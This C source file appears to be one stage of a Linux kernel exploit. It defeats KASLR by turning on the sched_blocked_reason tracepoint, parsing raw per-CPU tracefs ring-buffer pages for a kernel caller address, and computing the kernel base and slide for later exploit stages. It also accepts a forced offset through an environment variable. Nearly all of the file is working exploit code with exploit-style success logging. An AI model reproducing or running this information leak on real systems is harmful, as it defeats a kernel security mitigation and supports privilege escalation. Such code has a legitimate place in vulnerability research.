#include "common.h"

#define SLIDE_TRACEFS_ROOT "/sys/kernel/tracing"
#ifndef SLIDE_TRACEFS_EVENT_ID
#define SLIDE_TRACEFS_EVENT_ID 73
#endif
#ifndef SLIDE_ALIGNMENT_MASK
#define SLIDE_ALIGNMENT_MASK 0xffffULL
#endif

/* Runtime event ID detection: read /sys/kernel/tracing/events/sched/blocked_reason/id
 * Falls back to compile-time SLIDE_TRACEFS_EVENT_ID if unreadable. */
static uint16_t slide_tracefs_event_id_cached;
static int slide_tracefs_event_id_resolved;

static uint16_t slide_tracefs_get_event_id(void) {
  if (slide_tracefs_event_id_resolved) {
    return slide_tracefs_event_id_cached;
  }
  slide_tracefs_event_id_resolved = 1;
  slide_tracefs_event_id_cached = SLIDE_TRACEFS_EVENT_ID;

  char path[128];
  snprintf(path, sizeof(path),
           SLIDE_TRACEFS_ROOT "/events/sched/sched_blocked_reason/id");
  int fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
  if (fd < 0) {
    pr_info("slide tracefs event id file unavailable errno=%d; using default %u\n",
            errno, (unsigned)SLIDE_TRACEFS_EVENT_ID);
    return slide_tracefs_event_id_cached;
  }
  char buf[32];
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n > 0) {
    buf[n] = '\0';
    unsigned long id = strtoul(buf, NULL, 10);
    if (id > 0 && id <= 65535) {
      slide_tracefs_event_id_cached = (uint16_t)id;
      pr_success("slide tracefs event id=%u (runtime)\n",
                 (unsigned)slide_tracefs_event_id_cached);
    }
  }
  return slide_tracefs_event_id_cached;
}

static int slide_tracefs_write(const char *path, const char *value) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  size_t len = strlen(value);
  ssize_t wrote = write(fd, value, len);
  close(fd);
  return wrote == (ssize_t)len;
}

static int slide_tracefs_parse_page(
    const unsigned char *page, size_t page_len, uintptr_t *candidate_out) {
  if (page_len < 20) {
    return 0;
  }

  uint64_t commit = 0;
  memcpy(&commit, page + 8, sizeof(commit));
  size_t data_len = (size_t)(commit & 0xfffULL);
  size_t end = 16 + data_len;
  if (end > page_len) {
    end = page_len;
  }

  for (size_t pos = 16; pos + 4 <= end;) {
    uint32_t event_header = 0;
    memcpy(&event_header, page + pos, sizeof(event_header));
    uint32_t type_len = event_header & 0x1fU;
    if (type_len == 30) {
      pos += 8;
      continue;
    }
    if (type_len == 31) {
      pos += 12;
      continue;
    }
    if (type_len == 0 || type_len >= 29) {
      break;
    }

    size_t record_len = (size_t)type_len * 4;
    size_t record = pos + 4;
    if (record + record_len > end) {
      break;
    }
    uint16_t event_id = 0;
    memcpy(&event_id, page + record, sizeof(event_id));
    if (event_id == slide_tracefs_get_event_id() && record_len >= 24) {
      uint64_t caller = 0;
      memcpy(&caller, page + record + 16, sizeof(caller));
      uint64_t link_caller =
          KIMAGE_TEXT_BASE + SLIDE_TRACEFS_WORKER_CALLER_OFF;
      if (caller >= link_caller) {
        uint64_t candidate = caller - link_caller;
        if (candidate <= 0x1f8000ULL && (candidate & SLIDE_ALIGNMENT_MASK) == 0) {
          pr_success("slide tracefs caller=%016llx candidate=%08llx\n",
                     (unsigned long long)caller,
                     (unsigned long long)candidate);
          *candidate_out = (uintptr_t)candidate;
          return 1;
        }
      }
    }
    pos = record + record_len;
  }
  return 0;
}

static int slide_tracefs_leak_kernel_base(void) {
  static const char tracing_on[] =
      SLIDE_TRACEFS_ROOT "/tracing_on";
  static const char trace[] =
      SLIDE_TRACEFS_ROOT "/trace";
  static const char event_enable[] =
      SLIDE_TRACEFS_ROOT "/events/sched/sched_blocked_reason/enable";

  if (!slide_tracefs_write(tracing_on, "0") ||
      !slide_tracefs_write(event_enable, "1") ||
      !slide_tracefs_write(tracing_on, "1")) {
    pr_error("slide tracefs setup failed errno=%d\n", errno);
    return 0;
  }

  int trace_fd = open(trace, O_WRONLY | O_TRUNC | O_CLOEXEC);
  if (trace_fd >= 0) {
    close(trace_fd);
  }
  sleep(3);
  // keep tracing_on for pipe reading

  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  uintptr_t candidate = 0;
  int found = 0;
  for (int cpu = 0; cpu < cpu_count && !found; cpu++) {
    char path[128];
    snprintf(path, sizeof(path),
             SLIDE_TRACEFS_ROOT "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) {
      continue;
    }
    /* Retry with timeout: buffer might be empty at first */
    for (int retry = 0; retry < 100 && !found; retry++) {
      unsigned char page[4096];
      ssize_t got = read(fd, page, sizeof(page));
      if (got > 0) {
        if (slide_tracefs_parse_page(page, (size_t)got, &candidate)) {
          found = 1;
          break;
        }
      } else if (got < 0 && errno != EAGAIN && errno != EWOULDBLOCK) {
        break;
      }
      usleep(50000); /* 50ms retry interval */
    }
    close(fd);
  }
  // keep event enabled for next attempt
  if (!found) {
    pr_error("slide tracefs worker caller not found\n");
    return 0;
  }

  slide_p0_offset = candidate;
  kaslr_base = KIMAGE_TEXT_BASE + candidate;
  kaslr_slide = candidate;
  kaslr_done = 1;
  pr_success("slide-kaslr-ok source=tracefs pid=%d base=%016llx "
             "slide=%016llx p0_offset=%08zx\n",
             getpid(), (unsigned long long)kaslr_base,
             (unsigned long long)kaslr_slide, slide_p0_offset);
  return 1;
}

int slide_leak_kernel_base(void) {
  const char *forced_offset_arg = getenv("SLIDE_P0_OFFSET");
  if (forced_offset_arg && *forced_offset_arg) {
    char *end = NULL;
    errno = 0;
    unsigned long long value = strtoull(forced_offset_arg, &end, 0);
    if (errno || end == forced_offset_arg || *end || value > 0x1f0000ULL ||
        (value & SLIDE_ALIGNMENT_MASK) != 0) {
      pr_error("slide invalid forced p0 offset=%s\n", forced_offset_arg);
      return 0;
    }
    slide_p0_offset = (uintptr_t)value;
    kaslr_base = KIMAGE_TEXT_BASE + slide_p0_offset;
    kaslr_slide = slide_p0_offset;
    kaslr_done = 1;
    pr_success("slide-kaslr-ok source=forced pid=%d base=%016llx "
               "slide=%016llx p0_offset=%08zx\n",
               getpid(), (unsigned long long)kaslr_base,
               (unsigned long long)kaslr_slide, slide_p0_offset);
    return 1;
  }
  return slide_tracefs_leak_kernel_base();
}
